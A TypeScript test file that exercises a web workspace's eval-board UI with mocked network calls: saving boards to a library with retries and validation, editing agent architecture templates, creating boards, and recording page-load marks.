  vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
    sent.push({ url: String(input), body: JSON.parse(String(init?.body)) as Record<string, unknown> });
    const answer = await (answers.length > 1 ? answers.shift()! : answers[0]!);
    if (answer instanceof Error) throw answer;
    if (answer.body === RECEIPT) vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ eval_artifact: RECEIPT }));
    return new Response(JSON.stringify(answer.body), { status: answer.status ?? 200 });
  }));
  return sent;
}

/** Open the Save to library dialog of the board on screen. */
async function openSave(user: ReturnType<typeof userEvent.setup>) {
  await user.click(await screen.findByRole("button", { name: /^(?:Save to Evals|Update in Evals)$/ }));
  return within(screen.getByRole("dialog", { name: "Save to library" }));
}

describe("Save to library", () => {
  it("blocks an open library dialog from saving a board with an active repository write", { timeout: 1000 }, async () => {
    const user = userEvent.setup();
    const repoWrite = Promise.withResolvers<EddBoard>();
    const sent = stubSaves({ body: RECEIPT });
    vi.mocked(eddClient.fetchEddBoard).mockImplementation(async (id) => sampleBoard({ id }));
    vi.spyOn(eddClient, "scanEddRepo").mockReturnValue(repoWrite.promise);
    renderWorkspace({ board: "payments-eval", client: createQueryClient() });

    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));
    await panel.findByText("Updating repositories…");
    act(() => window.history.replaceState(null, "", "/tasks?section=edd&board=alerts-eval"));
    await screen.findByLabelText("Node label for agent-1");
    await openSave(user);
    act(() => window.history.replaceState(null, "", "/tasks?section=edd&board=payments-eval"));
    const dialog = within(await screen.findByRole("dialog", { name: "Save to library" }));
    expect(dialog.getByText("payments-eval")).toBeVisible();
    const save = dialog.getByRole("button", { name: "Save to library" });
    fireEvent.submit(save.closest("form")!);
    expect(sent).toHaveLength(0);
    expect(save).toBeDisabled();

    await act(async () => repoWrite.resolve(sampleBoard({ repos: [ATTACHED_REPO] })));
    await waitFor(() => expect(save).toBeEnabled());
    await user.click(save);
    expect(await dialog.findByRole("link", { name: "Open saved artifact" })).toHaveAttribute("href", SAVED_HREF);
    expect(sent).toHaveLength(1);
  });

  it("sends one save for two presses, then links to the copy and refreshes the owner's library and board", async () => {
    const user = userEvent.setup();
    const sent = stubSaves({ body: RECEIPT });
    const { client } = renderWorkspace();
    const mine = refinementKeys.evalArtifacts(USER_ID, { section: "edd" });
    const others = refinementKeys.evalArtifacts("someone-else");
    for (const key of [mine, others]) client.setQueryDefaults(key, { gcTime: Infinity });
    for (const key of [mine, others]) client.setQueryData(key, { pages: [], pageParams: [] });
    const dialog = await openSave(user);
    expect(screen.queryByRole("link", { name: "Open saved artifact" })).not.toBeInTheDocument();
    vi.mocked(eddClient.fetchEddBoard).mockClear();

    const submit = dialog.getByRole("button", { name: "Save to library" });
    act(() => { fireEvent.click(submit); fireEvent.click(submit); });

    expect(await dialog.findByRole("link", { name: "Open saved artifact" })).toHaveAttribute("href", SAVED_HREF);
    expect(dialog.getByRole("status")).toHaveTextContent("Saved to library.");
    expect(sent).toEqual([{
      url: expect.stringMatching(/\/refinement\/eval-artifacts\/edd\/payments-eval\/save$/),
      body: { request_id: UUID, include_scaffold: true },
    }]);
    expect(client.getQueryState(mine)?.isInvalidated).toBe(true);
    expect(client.getQueryState(others)?.isInvalidated).toBe(false);
    await waitFor(() => expect(eddClient.fetchEddBoard).toHaveBeenCalledTimes(1));

    act(() => { client.setQueryData(eddKeys.board(USER_ID, "payments-eval"), sampleBoard()); });
    await waitFor(() => expect(dialog.queryByRole("link")).not.toBeInTheDocument());
    expect(dialog.queryByRole("status")).not.toBeInTheDocument();
  });

  it("sends the chosen port base, drops it without the scaffold, and sends nothing for a port out of range", async () => {
    const user = userEvent.setup();
    const sent = stubSaves({ body: RECEIPT });
    renderWorkspace();
    const dialog = await openSave(user);

    await user.type(dialog.getByLabelText("Port base"), "80");
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    expect(await dialog.findByText("Port base must be an integer between 1024 and 64500.")).toBeVisible();
    expect(sent).toHaveLength(0);

    await user.type(dialog.getByLabelText("Port base"), "80");
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    await dialog.findByText("Saved to library.");
    await user.click(dialog.getByLabelText("Include Compose scaffold"));
    expect(dialog.getByLabelText("Port base")).toBeDisabled();
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    await waitFor(() => expect(sent).toHaveLength(2));

    expect(sent.map((save) => save.body)).toEqual([
      { request_id: UUID, include_scaffold: true, port_base: 8080 },
      { request_id: UUID, include_scaffold: false },
    ]);
    expect(sent[1]!.body.request_id).not.toBe(sent[0]!.body.request_id);
  });

  it.each<[string, SaveAnswer | Error]>([
    ["a 503", { status: 503, body: { detail: "Refinement is unavailable. Try again later." } }],
    ["an unreadable 200", { body: { section: "edd", id: "payments-eval" } }],
    ["a lost connection", new TypeError("Failed to fetch")],
  ])("repeats the same request after %s, also once the dialog was closed", async (_name, failure) => {
    const user = userEvent.setup();
    const sent = stubSaves(failure, { body: RECEIPT });
    renderWorkspace();
    let dialog = await openSave(user);
    await user.type(dialog.getByLabelText("Port base"), "20000");
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    expect(await dialog.findByRole("button", { name: "Retry save" })).toBeEnabled();
    expect(dialog.getByRole("alert")).toBeVisible();

    await user.click(dialog.getByRole("button", { name: "Close save to library" }));
    dialog = await openSave(user);
    await user.click(dialog.getByRole("button", { name: "Retry save" }));

    expect(await dialog.findByRole("link", { name: "Open saved artifact" })).toBeVisible();
    expect(dialog.queryByRole("alert")).not.toBeInTheDocument();
    expect(sent).toHaveLength(2);
    expect(sent[1]).toEqual(sent[0]);
    expect(sent[0]!.body.port_base).toBe(20000);
  });

  it.each(["option", "board"])("sends a new request once the %s changed after an uncertain save", async (changed) => {
    const user = userEvent.setup();
    const sent = stubSaves({ status: 503, body: { detail: "down" } }, { body: RECEIPT });
    const { client } = renderWorkspace();
    const dialog = await openSave(user);
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    await dialog.findByRole("button", { name: "Retry save" });

    if (changed === "option") await user.type(dialog.getByLabelText("Port base"), "20000");
    else act(() => { client.setQueryData(eddKeys.board(USER_ID, "payments-eval"), sampleBoard({ updated_at: "2027-01-01T02:00:00Z" })); });

    await user.click(await dialog.findByRole("button", { name: "Save to library" }));
    await waitFor(() => expect(sent).toHaveLength(2));
    expect(sent[1]!.body.request_id).toEqual(UUID);
    expect(sent[1]!.body.request_id).not.toBe(sent[0]!.body.request_id);
  });

  it.each([
    [403, "A signed-in browser session is required", "A signed-in browser session is required"],
    [404, "Eval artifact not found", "The item could not be found."],
    [409, "artifact_unavailable", "This artifact is unavailable."],
    [422, "The board is too large.", "The board is too large."],
  ])("keeps the options and unsaved path edits when the service answers %i", async (status, detail, shown) => {
    const user = userEvent.setup();
    const sent = stubSaves({ status, body: { detail } });
    renderWorkspace({ board: "payments-eval", view: "paths" });
    await user.type(await screen.findByDisplayValue("Primary checkout"), " v2");
    const dialog = await openSave(user);
    await user.type(dialog.getByLabelText("Port base"), "20000");
    await user.click(dialog.getByRole("button", { name: "Save to library" }));

    expect(await dialog.findByRole("alert")).toHaveTextContent(shown);
    expect(dialog.getByLabelText("Port base")).toHaveValue("20000");
    expect(screen.getByDisplayValue("Primary checkout v2")).toBeInTheDocument();
    expect(screen.queryByRole("link", { name: "Open saved artifact" })).not.toBeInTheDocument();
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    await waitFor(() => expect(sent).toHaveLength(2));
    expect(sent[1]!.body.request_id).not.toBe(sent[0]!.body.request_id);
  });

  it("closes on the missing board when a save is told the board is gone", async () => {
    const user = userEvent.setup();
    stubSaves({ status: 404, body: { detail: "Eval artifact not found" } });
    renderWorkspace({ board: "payments-eval" });
    const dialog = await openSave(user);
    vi.mocked(eddClient.fetchEddBoard).mockRejectedValue(new DatasetRequestError("Board not found", 404));
    await user.click(dialog.getByRole("button", { name: "Save to library" }));

    expect(await screen.findByText("Board not found.")).toBeVisible();
    expect(screen.queryByRole("dialog")).not.toBeInTheDocument();
  });

  it("keeps a late answer on the board it was sent for", async () => {
    const user = userEvent.setup();
    let answer!: (value: SaveAnswer) => void;
    stubSaves(new Promise<SaveAnswer>((resolve) => { answer = resolve; }));
    vi.mocked(eddClient.fetchEddBoard).mockImplementation(async (id) => sampleBoard({ id }));
    renderWorkspace({ board: "payments-eval" });
    let dialog = await openSave(user);
    await user.click(dialog.getByRole("button", { name: "Save to library" }));
    expect(await dialog.findByRole("button", { name: "Saving…" })).toBeDisabled();

    act(() => window.history.replaceState(null, "", "/tasks?section=edd&board=alerts-eval"));
    dialog = within(await screen.findByRole("dialog", { name: "Save to library" }));
    expect(dialog.getByText("alerts-eval")).toBeVisible();
    expect(dialog.getByRole("button", { name: "Save to library" })).toBeEnabled();
    await act(async () => { answer({ status: 503, body: { detail: "down" } }); });
    expect(dialog.queryByRole("alert")).not.toBeInTheDocument();

    act(() => window.history.replaceState(null, "", "/tasks?section=edd&board=payments-eval"));
    expect(await screen.findByRole("button", { name: "Retry save" })).toBeEnabled();
  });

  it("offers the stored copy and its pinned pull command on load, and the save, to a read-only identity", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      eval_artifact: { ...RECEIPT, saved_at: "2027-01-01T01:00:00Z", file_count: 4, total_bytes: 2048 },
    }));
    renderWorkspace({ canWrite: false });

    expect(await screen.findByRole("link", { name: /Saved in Evals · rev aaaaaaaa →/ })).toHaveAttribute("href", SAVED_HREF);
    const dialog = await openSave(user);
    const command = `se eval pull 'edd' 'payments-eval' --revision '${REVISION}'`;
    expect(dialog.getByText(command)).toBeVisible();
    const writeText = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue(undefined);
    await user.click(dialog.getByRole("button", { name: "Copy command" }));
    expect(writeText).toHaveBeenCalledWith(command);
  });

  it.each([
    { ...RECEIPT, section: "eval-plans" }, { ...RECEIPT, id: "../x" }, { section: "edd", id: "payments-eval" }, "payments-eval",
  ])("links to nothing for the unreadable stored copy %j", async (eval_artifact) => {
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ eval_artifact }));
    renderWorkspace();
    expect(await screen.findByRole("button", { name: "Save to Evals" })).toBeVisible();
    expect(screen.queryByRole("link", { name: /Saved in Evals/ })).not.toBeInTheDocument();
  });
});

describe("EDD-UI-1 shell, header parity, architecture bar and new board modal", () => {
  it("opens on Board first with tab counts, board picker counts, header/subnav parity, architecture edits, starter drop, and template_repo create", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValue({
      boards: [{ id: "payments-eval", name: "Payments Eval", node_count: 3, iteration_count: 2, updated_at: "2027-01-01T01:00:00Z" }],
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      eval_artifact: RECEIPT,
      generation_summary: { repos_scanned: 2, nodes_generated: 3, catalog_matches: 1, repo_names: ["example/payments", "example/billing"] },
      architecture: {
        template_id: "stirrup",
        template_name: "Stirrup (Artificial Analysis)",
        agent_pattern: "react_loop",
        framework: "Stirrup (MIT · Python / JS)",
        template_repo: "https://github.com/ArtificialAnalysis/Stirrup",
        delegated_harness: "",
        persistence_strategy: "Checkpoints",
        delegation_pattern: "Single loop",
        model_roadmap: {
          frontier_model: "Frontier first",
          eval_refinement_goal: "Analyze breaks",
          target_oss_model: "Distill OSS",
        },
      },
    }));
    vi.mocked(eddClient.fetchEddTemplates).mockResolvedValue({
      templates: [
        { id: "blank", name: "Blank / Undecided", agent_pattern: "tbd", summary: "Start blank.", suggested_nodes: [], suggested_edges: [] },
        {
          id: "langchain_persistent",
          name: "LangGraph / DeepAgents (Stateful / Persistent)",
          agent_pattern: "persistent_event",
          framework: "LangGraph + langchain-ai/deepagents",
          repo_url: "https://github.com/langchain-ai/deep-agent-template",
          runtime_note: "Pure OSS LangGraph/deepagents runtime.",
          summary: "OSS LangGraph Deep Agent.",
          persistence_strategy: "LangGraph checkpointer",
          delegation_pattern: "State-graph coordinator",
          suggested_nodes: [
            { id: "agent-1", label: "Duplicate Existing", kind: "agent", runtime_mode: "planned" },
            { id: "agent-checkpointer", label: "State & Checkpointer Store", kind: "data_store", runtime_mode: "seeded_sandbox", seed_strategy: "agent_fake_seed" },
          ],
          suggested_edges: [
            { id: "e-main-checkpointer", source: "agent-1", target: "agent-checkpointer", kind: "reads_writes", label: "Checkpoints & memory" },
          ],
        },
      ],
    });
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...sampleBoard(), ...next, updated_at: "2027-01-01T02:00:00Z",
    }));
    const createSpy = vi.spyOn(eddClient, "createEddBoard").mockResolvedValue(sampleBoard({ id: "ops-eval", name: "Ops Eval" }));

    renderWorkspace();
    expect(await screen.findByRole("region", { name: "Board nodes" })).toBeVisible();

    const views = within(screen.getByRole("group", { name: "EDD views" }));
    const viewButtons = views.getAllByRole("button");
    expect(viewButtons.map((btn) => btn.textContent?.replace(/\s+/g, " ").trim())).toEqual([
      "Board 3",
      "Paths & Probes 1",
      "Seed First",
      "Agent Loop & QA 2",
    ]);
    expect(viewButtons[0]).toHaveAttribute("aria-pressed", "true");

    const picker = screen.getByLabelText("EDD board");
    expect(within(picker).getByRole("option", { name: "Payments Eval (3 nodes · 2 runs)" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Generate from Repos" })).toBeVisible();
    expect(screen.getByRole("button", { name: "Update in Evals" })).toBeVisible();
    expect(screen.getByRole("link", { name: /Saved in Evals · rev aaaaaaaa →/ })).toHaveAttribute("href", SAVED_HREF);
    expect(screen.getByText("2 repos · 3 nodes · 1 fakes matched")).toBeVisible();
    expect(screen.getByText("Test checkout recovery flows")).toBeVisible();

    await user.click(screen.getByRole("button", { name: /Stirrup \(Artificial Analysis\)/ }));
    const drawer = await screen.findByRole("region", { name: "Agent Architecture and Model Track" });
    expect(within(drawer).getByText("Pure OSS LangGraph/deepagents runtime.")).toBeVisible();
    expect(within(drawer).getByRole("link", { name: /langchain-ai\/deep-agent-template/ })).toHaveAttribute("href", "https://github.com/langchain-ai/deep-agent-template");

    await user.click(within(drawer).getByRole("button", { name: /LangGraph \/ DeepAgents/ }));
    await user.clear(within(drawer).getByLabelText("Worker / Site Harness (optional)"));
    await user.type(within(drawer).getByLabelText("Worker / Site Harness (optional)"), "pi");
    await user.clear(within(drawer).getByLabelText("3. Open-Source Model Target"));
    await user.type(within(drawer).getByLabelText("3. Open-Source Model Target"), "Qwen 32B");
    await user.click(within(drawer).getByRole("button", { name: "Save architecture" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledWith("payments-eval", expect.objectContaining({
      architecture: expect.objectContaining({
        template_id: "langchain_persistent",
        delegated_harness: "pi",
        model_roadmap: expect.objectContaining({ target_oss_model: "Qwen 32B" }),
      }),
    })));

    await user.click(within(drawer).getByRole("button", { name: "Drop starter agent on board" }));
    expect(screen.queryByRole("region", { name: "Agent Architecture and Model Track" })).not.toBeInTheDocument();
    expect(within(screen.getByRole("region", { name: "Board nodes" })).getByDisplayValue("State & Checkpointer Store")).toBeVisible();
    expect(within(screen.getByRole("region", { name: "Board nodes" })).queryByDisplayValue("Duplicate Existing")).not.toBeInTheDocument();

    await user.click(screen.getByRole("button", { name: "New board" }));
    const modal = within(screen.getByRole("dialog", { name: "New EDD board" }));
    await user.type(modal.getByLabelText("Name"), "Ops Eval");
    await user.type(modal.getByLabelText("Template Repo / Harness URL (optional)"), "https://github.com/example/harness");
    await user.click(modal.getByRole("button", { name: /LangGraph \/ DeepAgents/ }));
    await user.click(modal.getByRole("button", { name: "Create board" }));
    await waitFor(() => expect(createSpy).toHaveBeenCalledWith({
      id: null,
      name: "Ops Eval",
      goal: "",
      template_id: "langchain_persistent",
      template_repo: "https://github.com/example/harness",
    }));
  });

  it("blocks repository writes while architecture edits are unsaved, preserves custom template_repo and passthrough fields, and supports Discard", async () => {
    const user = userEvent.setup();
    const board = sampleBoard({
      repos: [ATTACHED_REPO],
      architecture: {
        template_id: "blank",
        template_name: "Blank / Undecided",
        agent_pattern: "tbd",
        template_repo: "https://github.com/custom/my-harness",
        legacy_agent_repo: "/legacy/kept",
        notes: "keep-me",
        model_roadmap: { frontier_model: "Frontier A", eval_refinement_goal: "Goal B", target_oss_model: "OSS C" },
      },
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(board);
    vi.mocked(eddClient.fetchEddTemplates).mockResolvedValue({
      templates: [
        { id: "blank", name: "Blank / Undecided", agent_pattern: "tbd", summary: "Blank" },
        { id: "stirrup", name: "Stirrup", agent_pattern: "react_loop", framework: "Stirrup", repo_url: "https://github.com/ArtificialAnalysis/Stirrup", summary: "Loop" },
      ],
    });
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...board, ...next, updated_at: "2027-01-01T02:00:00Z",
    }));

    renderWorkspace();
    const archToggle = await screen.findByRole("button", { name: /Pattern: TBD/ });
    const panel = within(screen.getByRole("region", { name: "Repositories" }));
    const removeBtn = panel.getByRole("button", { name: "Remove repo example/payments, topic/ui" });
    expect(removeBtn).toBeEnabled();

    await user.click(archToggle);
    const drawer = within(await screen.findByRole("region", { name: "Agent Architecture and Model Track" }));
    await user.click(drawer.getByRole("button", { name: /Stirrup/ }));

    // Custom template_repo is preserved when switching templates, and repo writes are guarded while dirty.
    expect(drawer.getByLabelText("Template Repo (Local Path or GitHub URL)")).toHaveValue("https://github.com/custom/my-harness");
    expect(removeBtn).toBeDisabled();

    await user.click(drawer.getByRole("button", { name: "Discard" }));
    expect(removeBtn).toBeEnabled();

    await user.click(drawer.getByRole("button", { name: /Stirrup/ }));
    await user.click(drawer.getByRole("button", { name: "Save architecture" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledWith("payments-eval", {
      architecture: expect.objectContaining({
        template_id: "stirrup",
        template_repo: "https://github.com/custom/my-harness",
        legacy_agent_repo: "/legacy/kept",
        notes: "keep-me",
      }),
    }));
    expect(await drawer.findByText("Architecture saved.")).toBeVisible();
    expect(removeBtn).toBeEnabled();
  });

  it("keeps architecture drawer read-only when canWrite is false and wires Generate from Repos CTA", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    vi.mocked(eddClient.fetchEddTemplates).mockResolvedValue({
      templates: [
        {
          id: "stirrup", name: "Stirrup", agent_pattern: "react_loop", summary: "Loop",
          suggested_nodes: [{ id: "stirrup-1", label: "Stirrup Agent", kind: "agent" }],
          suggested_edges: [],
        },
      ],
    });

    const { unmount } = renderWorkspace({ canWrite: false });
    await screen.findByLabelText("Node label for agent-1");
    expect(screen.queryByRole("button", { name: "Generate from Repos" })).not.toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: /Pattern: TBD/ }));
    const roDrawer = within(await screen.findByRole("region", { name: "Agent Architecture and Model Track" }));
    expect(roDrawer.getByLabelText("Agent Pattern")).toBeDisabled();
    expect(roDrawer.queryByRole("button", { name: "Save architecture" })).not.toBeInTheDocument();
    expect(roDrawer.queryByRole("button", { name: "Drop starter agent on board" })).not.toBeInTheDocument();
    unmount();

    renderWorkspace({ canWrite: true });
    await screen.findByLabelText("Node label for agent-1");
    await user.click(screen.getByRole("button", { name: "Generate from Repos" }));
    expect(await screen.findByRole("dialog", { name: GENERATE })).toBeVisible();
  });

  it("hides Drop starter agent on board when template_id is not in the returned templates list", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      architecture: { template_id: "blank", template_name: "Blank / Undecided", agent_pattern: "tbd" },
    }));
    vi.mocked(eddClient.fetchEddTemplates).mockResolvedValue({
      templates: [
        {
          id: "stirrup", name: "Stirrup", agent_pattern: "react_loop", summary: "Loop",
          suggested_nodes: [{ id: "stirrup-1", label: "Stirrup Agent", kind: "agent" }],
          suggested_edges: [],
        },
      ],
    });

    renderWorkspace();
    await screen.findByLabelText("Node label for agent-1");
    await user.click(screen.getByRole("button", { name: /Pattern: TBD/ }));
    const drawer = within(await screen.findByRole("region", { name: "Agent Architecture and Model Track" }));
    await drawer.findByRole("button", { name: /Stirrup/ });
    expect(drawer.queryByRole("button", { name: "Drop starter agent on board" })).not.toBeInTheDocument();
  });

  it("skips pending-deleted saved node and edge IDs when dropping starter template nodes", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      architecture: { template_id: "langchain_persistent", template_name: "LangGraph", agent_pattern: "persistent_event" },
    }));
    vi.mocked(eddClient.fetchEddTemplates).mockResolvedValue({
      templates: [
        {
          id: "langchain_persistent", name: "LangGraph", agent_pattern: "persistent_event", summary: "Graph",
          suggested_nodes: [
            { id: "agent-1", label: "Re-added Agent", kind: "agent" },
            { id: "agent-checkpointer", label: "Checkpointer", kind: "data_store" },
          ],
          suggested_edges: [
            { id: "e-1", source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "re-added edge" },
          ],
        },
      ],
    });

    renderWorkspace();
    const nodesRegion = await screen.findByRole("region", { name: "Board nodes" });
    await user.click(within(nodesRegion).getByRole("button", { name: "Delete node Checkout Agent" }));
    expect(within(nodesRegion).queryByLabelText("Node label for agent-1")).not.toBeInTheDocument();

    await user.click(screen.getByRole("button", { name: /LangGraph/ }));
    const drawer = within(await screen.findByRole("region", { name: "Agent Architecture and Model Track" }));
    await user.click(await drawer.findByRole("button", { name: "Drop starter agent on board" }));

    expect(within(screen.getByRole("region", { name: "Board nodes" })).getByLabelText("Node label for agent-checkpointer")).toBeVisible();
    expect(within(screen.getByRole("region", { name: "Board nodes" })).queryByLabelText("Node label for agent-1")).not.toBeInTheDocument();
  });

  it("renders architecture template cards inside shared TileGrid and Tile in both drawer and modal", async () => {
    const user = userEvent.setup();
    renderWorkspace();
    await screen.findByLabelText("Node label for agent-1");

    await user.click(screen.getByRole("button", { name: /Pattern: TBD/ }));
    const drawer = within(await screen.findByRole("region", { name: "Agent Architecture and Model Track" }));
    const drawerTiles = await drawer.findAllByRole("article");
    expect(drawerTiles).toHaveLength(2);
    expect(drawerTiles[0]!.parentElement).toHaveClass("grid-cols-[repeat(auto-fill,minmax(min(100%,20rem),1fr))]");
    expect(drawerTiles[0]).toHaveClass("surface-card", "max-w-[28rem]");

    await user.click(screen.getByRole("button", { name: "New board" }));
    const modal = within(await screen.findByRole("dialog", { name: "New EDD board" }));
    const modalTiles = await modal.findAllByRole("article");
    expect(modalTiles).toHaveLength(2);
    expect(modalTiles[0]!.parentElement).toHaveClass("grid-cols-[repeat(auto-fill,minmax(min(100%,20rem),1fr))]");
    expect(modalTiles[0]).toHaveClass("surface-card", "max-w-[28rem]");
  });
});

/** How each row of the mark table is arranged: the two reads answer as the row names. */
const MARK_STATES: Record<string, () => Promise<unknown>> = {
  "boards pending": () => {
    vi.mocked(eddClient.fetchEddBoards).mockReturnValue(new Promise(() => undefined));
    renderWorkspace();
    return screen.findByText("Loading EDD boards…");
  },
  "boards read failed": () => {
    vi.mocked(eddClient.fetchEddBoards).mockRejectedValue(new DatasetRequestError("boards are down", 503));
    renderWorkspace();
    return screen.findByText("Refinement is unavailable. Try again later.");
  },
  "no boards": () => {
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValue({ boards: [] });
    renderWorkspace();
    return screen.findByText("No EDD boards yet.");
  },
  "boards read, the board pending": () => {
    vi.mocked(eddClient.fetchEddBoard).mockReturnValue(new Promise(() => undefined));
    renderWorkspace();
    return screen.findByText("Loading board…");
  },
  "boards read, the board read failed": () => {
    vi.mocked(eddClient.fetchEddBoard).mockRejectedValue(new DatasetRequestError("the board is down", 503));
    renderWorkspace();
    return screen.findByText("Refinement is unavailable. Try again later.");
  },
  "board read": () => {
    renderWorkspace();
    return screen.findByLabelText("Node label for agent-1");
  },
};

it("has an arrangement for every tasks-edd row of the mark table", () => {
  expect(Object.keys(MARK_STATES).sort()).toEqual(markCases("tasks-edd").map((row) => row.state).sort());
});

it.each(markCases("tasks-edd"))("sends $marks page_load with $state", async ({ state, marks }) => {
  visitFresh("/tasks?section=edd");
  await MARK_STATES[state]!();
  if (marks) await loadsSent(marks);
  expect(loads()).toHaveLength(marks);
});
